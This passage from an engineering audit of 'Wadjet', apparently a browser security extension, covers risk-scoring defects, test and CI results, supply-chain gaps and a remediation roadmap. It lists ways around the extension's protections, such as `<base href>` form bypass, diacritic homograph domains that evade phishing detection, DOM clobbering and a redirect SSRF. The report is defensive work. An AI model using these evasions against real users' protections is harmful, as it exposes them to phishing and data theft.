- **Location:** [risk-engine.ts](file:///d:/Mohamed/wadjet/src/scoring/risk-engine.ts#L194-L272), [risk-engine.ts](file:///d:/Mohamed/wadjet/src/scoring/risk-engine.ts#L274-L336), [risk-engine.ts](file:///d:/Mohamed/wadjet/src/scoring/risk-engine.ts#L397-L424), [risk-engine.ts](file:///d:/Mohamed/wadjet/src/scoring/risk-engine.ts#L478-L501), [risk-rules.ts](file:///d:/Mohamed/wadjet/src/scoring/risk-rules.ts#L51-L77), [explanations.ts](file:///d:/Mohamed/wadjet/src/scoring/explanations.ts#L132-L141)
- **Description:** Independent edge-case auditing of `assessWebsiteRisk` revealed five confirmed defects where missing/failed data or boundary inputs violate stated risk-scoring invariants (*"never treat missing or failed checks as proof of safety"*, *"override favorable scores on confirmed critical threats"*):
  1. **All Enabled External Threat-Intel Providers Failed → `85/100 Low Risk`:** When RDAP, URLhaus, and Safe Browsing are all enabled and all 3 fail (`3/6` active checks completed, `scanCoverage.status === 'incomplete'`, `confidence === 'limited'`), baselines are `74` (rep), `80` (phish), `96` (conn), `96` (priv), `96` (forms) → weighted average **`85` → `riskLevel: 'low'`, `finalVerdict: 'low_risk'`**.
  2. **Headers-Only Scan (Zero DOM / Forms / Trackers / Scripts / External Intel) → `83/100 Low Risk`:** When `hasPageSnapshot === false` (e.g., restricted page or content script failed to load) and zero external intel ran, having `headersCaptured === true` alone bypasses the `unknown` check (`risk-engine.ts:400`). The two `null` categories (`privacyTracking`, `formDataSharing`) are omitted from `totalWeight` (`0.70`), re-normalizing `(76×0.30 + 85×0.25 + 96×0.15) / 0.70 = 83.5` → **`83/100` (`low_risk`)**! Worse, `explanations.ts:134` emits *"with incomplete external coverage"* even though external checks were disabled and it was the **local DOM snapshot** that was missing.
  3. **Runtime Malformed `severity` Produces `overallScore: NaN`:** `calculateFindingPenalty` (`risk-rules.ts:56-61`) indexes `SEVERITY_PENALTIES[...][finding.severity]` with no fallback; an unexpected runtime string yields `undefined`, turning `totalPenalty` and `clampScore(NaN)` into `NaN`, which falls through `classifyVerdict` to `high_risk` with `overallScore: NaN`.
  4. **Zero/Invalid Weights Suppress `confirmedThreatOverride`:** `applyScoreOverrides` (`risk-engine.ts:295`) checks `if (confirmedCritical && overallScore !== null)`. If all scored categories have `0` or invalid weights (`initialOverallScore === null`), a critical `confirmed_threat` returns `confirmedThreatOverride: false`, `finalVerdict: 'unknown'`.
  5. **Unvalidated Custom `ScoringConfig` Thresholds:** If `config.thresholds.mediumRiskMin < 46` (e.g. `30`), `applyScoreOverrides:301` caps critical heuristics at `Math.max(35, mediumRiskMin - 11) = 35`, which is `>= 30` and misclassified as `medium_risk` instead of `high_risk`. Similarly, `confirmedThreatMaxScore` and `lowRiskMin < mediumRiskMin` are unvalidated and `clampScore` is not re-applied after overrides.
- **Evidence:** Empirical execution results:
  ```text
  4a. All 3 external checks FAILED:     { score: 85, riskLevel: 'low', verdict: 'low_risk', confidence: 'limited', coverage: 'incomplete', completed: '3/6' }
  4b. Headers-only (NO DOM, NO intel):  { score: 83, riskLevel: 'low', verdict: 'low_risk', confidence: 'limited', coverage: 'incomplete', summary: '...with incomplete external coverage...' }
  4c. Malformed severity:               overallScore: NaN, verdict: high_risk
  4d. Zero weights + confirmed threat:  { score: null, confirmedThreatOverride: false, verdict: 'unknown' }
  4e. mediumRiskMin=30 + crit heuristic:{ score: 35, riskLevel: 'medium', verdict: 'medium_risk' }
  ```
- **What Passed Verification:** Deterministic reproducibility, 80/79 and 50/49 default threshold boundaries, duplicate finding ID collision retention (higher priority kept), heuristic warnings never triggering `confirmed_threat` verdict, HTTPS-alone non-trustworthiness on lookalike phishing pages, and `unknown` verdict when snapshot + headers + external intel are all absent.
- **Technical Impact:** Users see a green **"Low Risk (83–85/100)"** badge on pages where Wadjet was unable to inspect the DOM/forms at all or where every enabled threat-intelligence provider failed.
- **Business Impact:** Direct contradiction of Wadjet's headline scoring integrity guarantee (*"never treats missing or failed checks or HTTPS alone as proof of safety"*).
- **Recommended Remediation:**
  1. Never allow `finalVerdict === 'low_risk'` when `scanCoverage.status === 'incomplete'` (e.g., cap `overallScore` at `Math.min(overallScore, thresholds.lowRiskMin - 1)` when enabled external checks failed or when `!hasPageSnapshot`, or return `unknown` when `!hasPageSnapshot && !hasCriticalOrHighLocalUrlRisk && !hasAnyExternalResult`).
  2. Distinguish missing local page snapshot vs failed external intel in `explanations.ts:133-135`.
  3. Trigger `confirmedThreatOverride` even when `initialOverallScore === null` (setting `overallScore = clampScore(config.confirmedThreatMaxScore)`).
  4. Validate/normalize `ScoringConfig` at entry (`0 <= mediumRiskMin <= lowRiskMin <= 100`, finite weights, cap heuristic critical strictly `< mediumRiskMin`), guard `calculateFindingPenalty` with `?? 0`, and guard `clampScore` against `NaN`.
- **Regression Test Recommendation:** Add dedicated edge-case tests in `tests/risk-scoring.test.ts` covering all 5 failure modes above (4a–4e).

---

## 8. Testing Assessment

### 8.1 Executed Verification Summary

| Suite / Gate | Command | Result | Duration | Notes |
| --- | --- | :---: | :---: | --- |
| TypeScript Typecheck | `npm run typecheck` | **PASS** | 23s | 0 errors across `src`, `tests`, `e2e`, `vite.config.ts`. |
| ESLint Security & Quality | `npm run lint` | **FAIL** | 43s | **5 errors** (`browser-api.ts:77,79`, `url-analyzer.ts:170`). |
| Prettier Format Check | `npm run format:check` | **FAIL** | 15s | **10 files** have style drift. |
| Vitest Automated Suite | `npm test` | **PASS** | 13.8s | **11 files, 74/74 tests passed** (`performance.test.ts` hit `1500ms` vs `< 1500ms` limit). |
| Vitest Code Coverage | `npx vitest run --coverage` | **UNAVAILABLE** | 12s | Failed: `MISSING DEPENDENCY '@vitest/coverage-v8'`. |
| Production MV3 Build + Audit | `npm run build` | **PASS** | 19s | Built `dist/` (24 assets + manifest); post-build audit passed. |
| Playwright Chromium MV3 E2E | `npm run test:e2e` | **PASS** | 21.2s | **4/4 real Chromium MV3 tests passed** (failed inside Windows sandbox with `0xC0000022`; succeeded outside sandbox). |
| Prod Dependency Audit | `npm audit --omit=dev --json` | **PASS** | <5s | **0 vulnerabilities** (7 prod packages). |
| Full Dependency Audit | `npm audit --json` | **FAIL** | <5s | **3 vulnerabilities: 2 Critical (`vitest`/`tinypool` RCE), 1 Moderate (`@vitest/mocker`)**. |

*Environment note:* `npm audit` and `npm run test:e2e` require network access / unsandboxed Chromium process creation and were verified outside the terminal sandbox with full execution logs recorded.

### 8.2 Testing Quality Finding

#### `MED-TEST-001` — Missing Coverage Tooling, Zero UI Unit Tests, Narrow E2E Threat Coverage, and Flaky Performance Assertion

- **Severity:** Medium
- **Classification:** Maintainability issue / Testing gap
- **Category:** Testing Quality
- **Location:** [vite.config.ts](file:///d:/Mohamed/wadjet/vite.config.ts#L31-L36), [package.json](file:///d:/Mohamed/wadjet/package.json#L17-L20), [performance.test.ts](file:///d:/Mohamed/wadjet/tests/performance.test.ts#L42), [wadjet-extension.spec.ts](file:///d:/Mohamed/wadjet/e2e/wadjet-extension.spec.ts#L240-L252)
- **Description:** While the existing 74 Vitest tests genuinely validate important security/privacy invariants (spy-verified zero `.value`/`.files` access, sender/frame/URL spoofing, navigation-race abort, SW restart recovery, TOCTOU method mutation, Punycode decoding, DNR rollback), critical testing gaps remain:
  1. **No Coverage Tooling or Thresholds:** `@vitest/coverage-v8` is not installed and `vite.config.ts` has no `test.coverage` block, leaving critical branch coverage unmeasured and unenforced in CI.
  2. **Zero React UI / Hook Unit Tests:** All 16 UI files (`PopupApp.tsx`, `DetailedReportView.tsx`, `PrivacyDashboardView.tsx`, `WarningApp.tsx`, `SettingsView.tsx`, `ReportApp.tsx`, `ErrorBoundary.tsx`, `useSettings.ts`, `useTabScan.ts`, and components) have zero Vitest unit/component tests.
  3. **E2E Warning Interstitial Never Tests an Active Threat:** `e2e/wadjet-extension.spec.ts:247` navigates directly to `warning.html` without a token, testing only the `"Security Warning Expired"` fallback state — never triggering an active warning interstitial, inspecting a full warning report, or testing Return to Safety / Proceed Anyway in real Chromium.
  4. **Missing Adversarial Scenarios:** No tests cover `<base href>` redirection, `mailto:`/`data:` form actions, nameless cookies, Latin diacritic Punycode homographs, 512B+ CSP headers, RDAP private-suffix domains, `tabs.onReplaced`, DOM clobbering, oversized external JSON responses, or `risk-engine.ts` all-failed / headers-only / malformed-severity cases.
  5. **Razor-Edge Flaky Performance Test:** `tests/performance.test.ts:42` asserts `elapsedMs < 1500` and ran at **`1500ms`** during this audit.
- **Technical Impact:** Critical regressions in UI rendering, warning flows, and adversarial bypass paths can ship undetected.
- **Business Impact:** False confidence in CI green builds and intermittent CI flakiness.
- **Recommended Remediation:** Install `@vitest/coverage-v8` and enforce branch/line thresholds (e.g., ≥85% on `security/`, `privacy/`, `scoring/`, `integrations/`, `shared/`); add component tests for UI views/hooks; expand E2E to test a live warning interstitial + Return to Safety + Proceed Anyway flow; add regression tests for every confirmed finding (`MED-SEC-001` through `MED-SCORE-001`); decouple jsdom setup from the benchmark timer or measure deterministic operation counts alongside generous wall-clock margins.

---

## 9. CI/CD and Supply-Chain Security Assessment

### 9.1 Dependency & Build Inventory

- **Production runtime dependencies (4 direct, 7 total locked):** `react@19.3.1`, `react-dom@19.3.1`, `lucide-react@0.511.0`, `tldts@7.6.4` — **0 known CVEs** (`npm audit --omit=dev`).
- **Development dependencies (16 direct, 333 total locked):** **`vitest@3.2.7`** pulls in vulnerable **`tinypool`** (**2 Critical RCE advisories**: `GHSA-5gmw-xhrv-c9v3`, `GHSA-85c8-ppgw-ccpr`) and **`@vitest/mocker`** (**2 Moderate advisories**: `GHSA-82fw-gwwq-j7x9`, `GHSA-qxg6-89mg-rqv8`).
- **Lockfile:** `package-lock.json` (lockfileVersion 3, 170 KB) is committed and CI uses `npm ci`.
- **Reproducibility:** Vite UI build uses content hashes (`assets/[name]-[hash].js`), sourcemaps disabled (`sourcemap: false`), and icons are deterministically generated via pure-Node `scripts/generate-icons.mjs`.

### 9.2 CI/CD & Supply-Chain Findings

#### `MED-CICD-001` — Quality Gates Failing Today & CI Blinds Itself to Critical `devDependencies` RCE CVEs

- **Severity:** High
- **Classification:** Confirmed defect
- **Category:** CI/CD & Supply-Chain Security
- **Location:** [.github/workflows/ci.yml](file:///d:/Mohamed/wadjet/.github/workflows/ci.yml#L36-L46), [browser-api.ts](file:///d:/Mohamed/wadjet/src/shared/browser-api.ts#L77-L79), [url-analyzer.ts](file:///d:/Mohamed/wadjet/src/security/url-analyzer.ts#L170), [package.json](file:///d:/Mohamed/wadjet/package.json#L46)
- **Description:**
  1. The repository as checked out fails both `npm run lint` (5 errors) and `npm run format:check` (10 files), proving recent edits bypassed the CI quality gate (`npm run verify`).
  2. `.github/workflows/ci.yml:46` executes `npm audit --omit=dev --audit-level=high`, which completely ignores `devDependencies`. Executed full `npm audit --json` uncovered **2 Critical RCE vulnerabilities** in `vitest@3.2.7` / `tinypool` and **1 Moderate** in `@vitest/mocker` (remediated in `vitest` >= 4.1.12 / 5.1.2). Because Vitest executes in CI runners and developer workstations with access to repository secrets and build outputs, critical RCE vulnerabilities in test/build tooling represent a material supply-chain risk.
- **Evidence:** Direct command execution logs in Section 8.1 (`npm run lint` exit 1, `npm run format:check` exit 1, `npm audit --json` reporting `critical: 2, moderate: 1`).
- **Technical Impact:** Broken CI baseline and unpatched critical CVEs in the CI/build toolchain.
- **Business Impact:** Enterprise security compliance audits (SOC 2 / ISO 27001 / SSDLC) fail when critical CVEs in build pipelines are suppressed or quality gates are red.
- **Recommended Remediation:** Fix the 5 ESLint errors and 10 Prettier violations; upgrade `vitest` to a patched release (`>=4.1.12` / `5.x`); add a second CI audit gate covering *all* dependencies (`npm audit --audit-level=high`) alongside `--omit=dev --audit-level=moderate`.
- **Regression Test Recommendation:** Enforce branch protection requiring `quality-and-security` and `e2e-chromium-mv3` checks to pass before merge.

---

#### `MED-CICD-002` — Unpinned GitHub Actions, Incomplete Post-Build Bundle Audit, Missing SBOM/Release Integrity, and Firefox MV3 Host-Permission Gap

- **Severity:** Medium
- **Classification:** Confirmed defect / Governance gap
- **Category:** CI/CD, Supply Chain & Cross-Browser MV3 Compliance
- **Location:** [.github/workflows/ci.yml](file:///d:/Mohamed/wadjet/.github/workflows/ci.yml#L22-L77), [build-extension.mjs](file:///d:/Mohamed/wadjet/scripts/build-extension.mjs#L47-L62), [build-extension.mjs](file:///d:/Mohamed/wadjet/scripts/build-extension.mjs#L264-L288), [eslint.config.mjs](file:///d:/Mohamed/wadjet/eslint.config.mjs#L7)
- **Description:**
  1. **Unpinned GitHub Actions:** `actions/checkout@v4`, `actions/setup-node@v4`, `actions/upload-artifact@v4`, and `actions/download-artifact@v4` are pinned to mutable major version tags rather than immutable 40-char commit SHAs.
  2. **Incomplete Post-Build Bundle Audit:** `scripts/build-extension.mjs:264-288` (`verifyScriptSafety`) checks `innerHTML`/`outerHTML`/`__resetInMemoryVolatileStateForTests` **only** on `background.js` and `content.js` — completely skipping all UI JS chunks in `dist/assets/*.js`, and not checking `insertAdjacentHTML`, `eval(`, `new Function`, or `__getVolatileStateSizesForTests`. Secret scanning (`SECRET_PATTERNS`) covers only 3 regexes on `dist/` and never scans source/history.
  3. **Missing Supply-Chain Artifacts & Release Pipeline:** No SBOM generation (CycloneDX/SPDX), no SHA-256 checksums or release provenance attestations (`actions/attest-build-provenance`), no automated Dependabot/Renovate config, and `scripts/` is excluded from ESLint/Prettier.
  4. **Unverified Multi-Browser Builds & Firefox MV3 Host-Permission Model:** CI runs only `npm run build` (Chromium), never `npm run build:all` (Firefox & Safari). More importantly, `dist-firefox/manifest.json` declares `host_permissions: ["http://*/*", "https://*/*"]`, which Firefox MV3 treats as **optional until explicitly granted by the user** — yet Wadjet has no runtime check (`permissions.contains`) or onboarding prompt to request host access on Firefox, meaning content scripts and `webRequest` listeners can silently fail to run on Firefox installs.
- **Technical Impact:** Supply-chain exposure to compromised upstream Action tags, blind spots in UI bundle audits, and broken out-of-the-box scanning on Firefox MV3.
- **Business Impact:** Fails enterprise vendor security questionnaires (SBOM, provenance, pinned CI) and degrades cross-browser reliability.
- **Recommended Remediation:** Pin all GitHub Actions to commit SHAs; extend `verifyScriptSafety` in `build-extension.mjs` to scan `dist/assets/*.js` and check `insertAdjacentHTML` / `__getVolatileStateSizesForTests` / `new Function`; run `npm run build:all` and CycloneDX SBOM + SHA-256 checksum generation in CI; add Dependabot + gitleaks secret scanning; lint `scripts/*.mjs`; implement Firefox MV3 `permissions.contains` / permission-grant UI banner when host permissions are not granted.

---

#### `MED-DOC-001` — Documentation & UI Copy Drift From Actual Implementation

- **Severity:** Low
- **Classification:** Confirmed defect
- **Category:** Documentation & Engineering Governance
- **Location:** [CHANGELOG.md](file:///d:/Mohamed/wadjet/CHANGELOG.md#L15), [API_INTEGRATIONS.md](file:///d:/Mohamed/wadjet/docs/API_INTEGRATIONS.md#L18), [API_INTEGRATIONS.md](file:///d:/Mohamed/wadjet/docs/API_INTEGRATIONS.md#L37), [SECURITY_LIMITATIONS.md](file:///d:/Mohamed/wadjet/docs/SECURITY_LIMITATIONS.md), [CHROME_WEB_STORE.md](file:///d:/Mohamed/wadjet/docs/CHROME_WEB_STORE.md#L66-L68), [WarningApp.tsx](file:///d:/Mohamed/wadjet/src/warning/WarningApp.tsx#L153), [navigation-monitor.ts](file:///d:/Mohamed/wadjet/src/background/navigation-monitor.ts#L764-L771)
- **Description:** Multiple documented claims diverge from verified runtime behavior:
  1. `CHANGELOG.md:15` states extension CSP uses `connect-src 'self';`, whereas `public/manifest.json:58` uses `connect-src 'self' https:;`.
  2. `docs/API_INTEGRATIONS.md:18, 37` claims RDAP blocks plaintext/private redirects before sending and never sends subdomains (contradicted by `MED-SEC-002` and `MED-PRIV-002`).
  3. `docs/SECURITY_LIMITATIONS.md` omits `all_frames: false` (iframe form invisibility) and omits that the warning interstitial redirects tabs **post-load** (after page HTML/JS executes), while `WarningApp.tsx:153` states *"Wadjet paused navigation to..."*.
  4. `docs/CHROME_WEB_STORE.md:66-68` checks off automated gates as passing while `npm run lint` and `npm run format:check` fail.
  5. `clearAllTemporaryData()` (`navigation-monitor.ts:764-771`) counts only RAM Maps/Sets and reports `0` cleared items after a service-worker restart even when `chrome.storage.session` entries were purged.
- **Technical Impact:** Misleads developers, reviewers, and security auditors about exact behavioral guarantees.
- **Business Impact:** Store review rejections (Chrome Web Store / Mozilla AMO) or enterprise procurement pushback when claims do not match code.
- **Recommended Remediation:** Reconcile all five discrepancies after fixing the underlying P0/P1 defects; update `clearAllTemporaryData()` to count session-storage keys purged alongside RAM entries; update `WarningApp.tsx:153` to accurately state *"Wadjet interrupted your visit to..."* (or *"detected high-risk indicators on..."*).

---

## 10. Prioritized Findings Register

| ID | Severity | Type | Category | Primary Location(s) | Summary |
| --- | :---: | --- | --- | --- | --- |
| **MED-SEC-001** | **High** | Confirmed defect | Security (Forms) | `src/content/form-analyzer.ts:218`, `src/security/form-evaluator.ts:92`, `src/content/submission-monitor.ts:373` | `<base href>` bypasses cross-domain, HTTP downgrade, mutation, and TOCTOU form protections |
| **MED-SEC-002** | **High** | Confirmed defect | Security (SSRF) | `src/integrations/api-guard.ts:137-152`, `src/integrations/rdap.ts:263` | RDAP uses `redirect: 'follow'` before checking HTTPS/private-host targets |
| **MED-PRIV-001** | **High** | Confirmed defect | Privacy (Cookies) | `src/privacy/cookie-analyzer.ts:196`, `src/shared/message-validation.ts:253` | Nameless cookies (no `=`) leak raw cookie values as cookie names |
| **MED-SCORE-001** | **High** | Confirmed defect | Risk Scoring | `src/scoring/risk-engine.ts:295, 397-424, 488`, `src/scoring/risk-rules.ts:56` | All-failed external intel (`3/6`) and headers-only (no DOM) still score 83–85 `Low Risk`; `NaN` & config bugs |
| **MED-CICD-001** | **High** | Confirmed defect | CI/CD & Supply Chain | `.github/workflows/ci.yml:46`, `src/shared/browser-api.ts:77`, `src/security/url-analyzer.ts:170` | `npm run lint` (5 errors) & `format:check` (10 files) failing; CI hides 2 Critical RCE CVEs in `vitest`/`tinypool` |
| **MED-PRIV-002** | **Medium** | Confirmed defect | Privacy (Network) | `src/background/scan-orchestrator.ts:120`, `src/integrations/rdap.ts:255`, `src/integrations/safe-browsing.ts:215` | RDAP leaks multi-tenant subdomains (`*.github.io`); Safe Browsing sends full query strings without explicit disclosure |
| **MED-SEC-003** | **Medium** | Confirmed defect | Security (Forms/DOM) | `src/security/form-evaluator.ts:86`, `src/content/submission-monitor.ts:63, 385, 493`, `public/manifest.json:45` | `mailto:` forms rated `safe`; `all_frames: false` iframe gap; predictable `data-wadjet-guard`; DOM clobbering |
| **MED-SEC-004** | **Medium** | Confirmed defect | Security (Phishing) | `src/security/phishing-detector.ts:211-222, 469-535` | Multi-diacritic Latin IDN homographs (`pàypàl.com`, `góògle.com`) evade lookalike detection; ccTLD/cross-brand FPs |
| **MED-SEC-005** | **Medium** | Confirmed defect | Security (Headers) | `src/background/navigation-monitor.ts:860`, `src/security/connection-security-analyzer.ts:92` | 512-byte header truncation breaks real-world enterprise CSP and `frame-ancestors` grading |
| **MED-SEC-006** | **Medium** | Confirmed defect | Security (Validation/DoS) | `src/shared/message-validation.ts:164, 198, 219`, `src/integrations/*.ts` | Unsanitized form URLs in snapshot validator; unbounded `response.json()` size in external API clients |
| **MED-PRIV-003** | **Medium** | Confirmed defect | Privacy (Lifecycle) | `src/background/navigation-monitor.ts:454-477, 833-959`, `src/security/url-analyzer.ts:479` | Async write-after-delete session race; missing `tabs.onReplaced`; non-canonical IPv6 private-host check gap |
| **MED-PERF-001** | **Medium** | Optimization opportunity | Performance | `src/content/index.ts:113-172`, `src/content/form-analyzer.ts:143`, `src/background/navigation-monitor.ts:384` | 166.8 KB `document_start` bundle; 400 `querySelector`/batch MutationObserver; 2–3× redundant scans; wasted aborted scans |
| **MED-ARCH-001** | **Medium** | Architectural concern | Architecture / Maint. | `src/background/navigation-monitor.ts`, `src/integrations/safe-browsing.ts:164-186`, `src/report/DetailedReportView.tsx` | 976-LOC God module with 13 mutable globals; copy-paste dead block; inverted UI deps; 22 unused exports |
| **MED-CICD-002** | **Medium** | Confirmed defect | CI/CD & MV3 | `.github/workflows/ci.yml`, `scripts/build-extension.mjs:264-288`, `dist-firefox/manifest.json` | Unpinned Actions; bundle audit skips UI chunks; no SBOM/provenance; unverified Firefox/Safari builds & FF host perms |
| **MED-TEST-001** | **Medium** | Maintainability issue | Testing | `vite.config.ts`, `tests/performance.test.ts:42`, `e2e/wadjet-extension.spec.ts:247` | No coverage tooling/thresholds; zero UI unit tests; E2E doesn't test live warning flow; flaky 1500ms test |
| **MED-DOC-001** | **Low** | Confirmed defect | Documentation | `CHANGELOG.md:15`, `docs/API_INTEGRATIONS.md`, `docs/SECURITY_LIMITATIONS.md`, `WarningApp.tsx:153` | CSP, RDAP, iframe/interstitial timing, QA checklist, and post-restart clear-count discrepancies |
| **MED-SEC-007** | **Low** | Potential vulnerability | Security (MV3 Scope) | `src/shared/storage.ts:101`, `public/manifest.json:58`, `src/background/navigation-monitor.ts:730` | Plaintext API keys in `storage.local`; broad `connect-src https:`; domain-wide session bypass scope |

---

## 11. Remediation Roadmap

### P0: Critical Vulnerabilities, Privacy Violations & Broken Release Gates (Fix Immediately Before Any Distribution)

| Item | Finding(s) | Concrete Action | Complexity |
| --- | --- | --- | :---: |
| **P0-1** | `MED-PRIV-001` | Skip nameless cookie entries (`if (eqIndex <= 0) continue`) in `cookie-analyzer.ts:196` and add unit regression test. | **Small** |
| **P0-2** | `MED-SEC-001` | Resolve form `action`, `formaction`, `iframe[src]`, `a[href]`, and resources against `doc.baseURI \|\| pageUrl` while comparing cross-domain ownership against `pageUrl`; observe `<base href>` mutations; add unit + Playwright E2E regression tests. | **Medium** |
| **P0-3** | `MED-SEC-002` | Replace `redirect: 'follow'` in `api-guard.ts` with a bounded manual redirect loop (`redirect: 'manual'`, max 5 hops) validating HTTPS and `!isPrivateOrLocalHost` *before* every redirect hop. | **Small** |
| **P0-4** | `MED-CICD-001` | Fix the 5 ESLint errors (`browser-api.ts:77,79`, `url-analyzer.ts:170`), run Prettier across the 10 drifted files, upgrade `vitest` to a patched release (`>=4.1.12`/`5.x`) eliminating `tinypool` Critical RCE CVEs, and add full-dependency `npm audit` to CI. | **Small** |

### P1: High-Risk Security, Privacy & Scoring Reliability Issues (Fix Prior to Enterprise Pilot)

| Item | Finding(s) | Concrete Action | Complexity |
| --- | --- | --- | :---: |
| **P1-1** | `MED-SCORE-001` | Prevent `low_risk` verdicts when `scanCoverage.status === 'incomplete'` (e.g., all enabled external checks failed or `!hasPageSnapshot`); preserve `confirmedThreatOverride` even on null weighted baseline; validate `ScoringConfig` thresholds; guard `NaN` in `risk-rules.ts`; fix `explanations.ts:134` local-vs-external incomplete copy. | **Medium** |
| **P1-2** | `MED-PRIV-002` | Stop sending private-suffix tenant subdomains (`*.github.io`, etc.) to `rdap.org`; explicitly disclose Safe Browsing query-string transmission (or offer query-stripped lookup) and hash Safe Browsing RAM cache keys. | **Small** |
| **P1-3** | `MED-SEC-003` | Flag non-HTTP/HTTPS form actions (`mailto:`, `data:`, `ftp:`) as `high` risk; use prototype-safe `HTMLFormElement.prototype.*.call` to prevent DOM clobbering; handle empty `formaction=""`; remove predictable static `data-wadjet-guard="true"` host attribute; document `all_frames: false`. | **Medium** |
| **P1-4** | `MED-SEC-004` | Apply `NFKD` + combining-mark stripping (`\p{Mn}`) in `normalizeHomoglyphSkeleton` to catch multi-diacritic Latin homographs; reduce false positives on cross-brand subdomains and major regional ccTLDs. | **Small** |
| **P1-5** | `MED-SEC-005` | Raise CSP header capture limit in `navigation-monitor.ts:860` to 8,192 bytes (combined 16,384) and support `script-src-elem`. | **Small** |
| **P1-6** | `MED-SEC-006` | Sanitize `actionUrl`, `previousActionUrl`, and `alternateDestinations` in `validateDetectedForm`; add a bounded-byte JSON reader (≤512 KB) in `api-guard.ts` for all external API responses. | **Small** |
| **P1-7** | `MED-PRIV-003` | Re-verify navigation epoch/abort across `writeSessionItem` & `handleRealTimeAlerts` in `scanTab`; register `chrome.tabs.onReplaced`; canonicalize IPv6 hextets in `isPrivateIpv6`; add ESLint rule forbidding `.value`/`.defaultValue`/`.files`/`FormData` in `src/content/**`. | **Small** |

### P2: Maintainability, Architecture, Testing & CI/CD Improvements

| Item | Finding(s) | Concrete Action | Complexity |
| --- | --- | --- | :---: |
| **P2-1** | `MED-ARCH-001` | Delete duplicate dead block in `safe-browsing.ts:164-186`; decompose `navigation-monitor.ts` into cohesive instantiable services (eliminating 13 globals & test-only exports); move shared UI components/hooks from `src/popup/` to `src/ui/`; prune 22 unused exports & legacy shims. | **Large** |
| **P2-2** | `MED-PERF-001` | Short-circuit `MutationObserver` when `autoScan` & form warnings are disabled; combine duplicate `a[href]`/`iframe[src]`/`[form]` DOM traversals; eliminate wasted `runSiteScan()` on aborted scans; coalesce duplicate `DOMContentLoaded` + `onCompleted` scans. | **Medium** |
| **P2-3** | `MED-TEST-001` | Install `@vitest/coverage-v8` with enforced CI thresholds; add React component/hook tests for all 5 UI screens; extend Playwright E2E to exercise live threat warning interstitial + Return/Proceed; stabilize `performance.test.ts`. | **Medium** |
| **P2-4** | `MED-CICD-002` | Pin GitHub Actions to commit SHAs; extend `build-extension.mjs` audit to scan `dist/assets/*.js` and check `insertAdjacentHTML`/`eval`/`__getVolatileStateSizesForTests`; add `build:all`, CycloneDX SBOM, SHA-256 release manifests, Dependabot, and `scripts/` linting; add Firefox MV3 host-permission check/prompt. | **Medium** |
| **P2-5** | `MED-DOC-001`, `MED-SEC-007` | Sync `CHANGELOG.md`, `API_INTEGRATIONS.md`, `SECURITY_LIMITATIONS.md`, `CHROME_WEB_STORE.md`, and `WarningApp.tsx` copy with actual behavior; fix post-restart cleared count in `clearAllTemporaryData`; narrow session bypass scope from whole `registrableDomain` to `(hostname, severity)`. | **Small** |

### P3: Long-Term Optimizations & Architectural Evolution

| Item | Finding(s) | Concrete Action | Complexity |
| --- | --- | --- | :---: |
| **P3-1** | `MED-PERF-001` | Eliminate `tldts` duplication from `content.js` (shifting PSL classification to `background.js` or a tiny fast-path) to shrink `document_start` content script payload from 166.8 KB to <50 KB. | **Large** |
| **P3-2** | `MED-ARCH-001` | Split `DetailedReportView.tsx` (850 LOC) and `url-analyzer.ts` (854 LOC) into focused sub-modules; externalize brand & tracker signature datasets into versioned JSON/TS catalogs for easier enterprise updates. | **Medium** |
| **P3-3** | `MED-SEC-003` | Evaluate optional opt-in `all_frames` frame-level form inspection (with strict `frameId`-scoped message validation) for enterprise deployments requiring embedded checkout-iframe form protection. | **Large** |

---

## 12. Final Enterprise Readiness Assessment

### Scoring Methodology

Each engineering dimension is scored from **0 to 100** using evidence gathered directly from source inspection, static graph/bundle analysis, empirical adversarial execution, and live automated test/build/audit runs:
- **90–100:** Enterprise production-ready; verified defense-in-depth, zero high/critical defects, automated enforceable gates.
- **75–89:** Strong engineering foundation with minor gaps; safe after targeted P1/P2 hardening.
- **60–74:** Solid core design undermined by confirmed high/medium defects or broken gates; **blocked** from enterprise release until P0/P1 remediated.
- **< 60:** Material systemic risk requiring immediate remediation before external distribution.

Per enterprise audit governance, **high scores in documentation or MV3 manifest hygiene do not offset confirmed security bypasses, privacy breaches, or broken CI/supply-chain gates**.

### Dimension Scorecard

| Engineering Dimension | Score (0–100) | Weight | Evidence & Justification |
| --- | :---: | :---: | --- |
| **1. Architecture & Design Quality** | **74** | 10% | **+:** Zero circular imports across 54 files, clean pure domain analyzers (`security/`, `privacy/`, `scoring/`), crisp 4-zone trust-boundary model. **−:** 976-LOC God module (`navigation-monitor.ts`) with 13 mutable globals, test-only prod exports, monolithic UI views, inverted `popup` imports, duplicated `tldts` in `content.js`. |
| **2. Chrome Manifest V3 Compliance** | **79** | 10% | **+:** Strict `script-src 'self'`, zero forbidden permissions (`cookies`, `history`, `<all_urls>`, `externally_connectable`, `web_accessible_resources`), synchronous listener init, versioned default-off DNR ruleset. **−:** Undocumented `all_frames: false` iframe gap, broad `connect-src 'self' https:`, missing `tabs.onReplaced`, unaddressed Firefox MV3 optional `host_permissions`. |
| **3. Security Posture** | **64** | 20% | **+:** Strong sender/frame/URL validation, prototype-pollution protection, zero `innerHTML`, closed Shadow DOM, RFC 3492 Punycode decoder, offline PSL, pinned submission approvals. **−:** Confirmed `<base href>` bypass (`MED-SEC-001`), post-factum RDAP redirect SSRF (`MED-SEC-002`), `mailto:` bypass & predictable `data-wadjet-guard` & DOM clobbering (`MED-SEC-003`), multi-diacritic homograph evasion (`MED-SEC-004`), 512B CSP truncation (`MED-SEC-005`), unsanitized snapshot form URLs & unbounded external JSON (`MED-SEC-006`). |
| **4. Privacy Compliance** | **76** | 20% | **+:** Verified zero telemetry/accounts, zero form `.value`/`.files`/`FormData` access, zero browsing history in `chrome.storage.local`, zero outbound traffic in Local-Only Mode, strict API-key isolation from content scripts. **−:** Confirmed nameless cookie value leak (`MED-PRIV-001`), RDAP multi-tenant subdomain leak & undisclosed Safe Browsing query strings (`MED-PRIV-002`), async session cleanup race & missing `tabs.onReplaced` (`MED-PRIV-003`). |
| **5. Risk Scoring Correctness** | **68** | 10% | **+:** Deterministic 30/25/15/15/15 model, 3-tier evidence taxonomy, confirmed critical threat override, HTTPS non-trustworthiness invariant. **−:** All-failed external checks (`3/6`) and headers-only scans (no DOM) still award `83–85 Low Risk` (`MED-SCORE-001`), plus `NaN` propagation on malformed severity, zero-weight override omission, and unvalidated thresholds. |
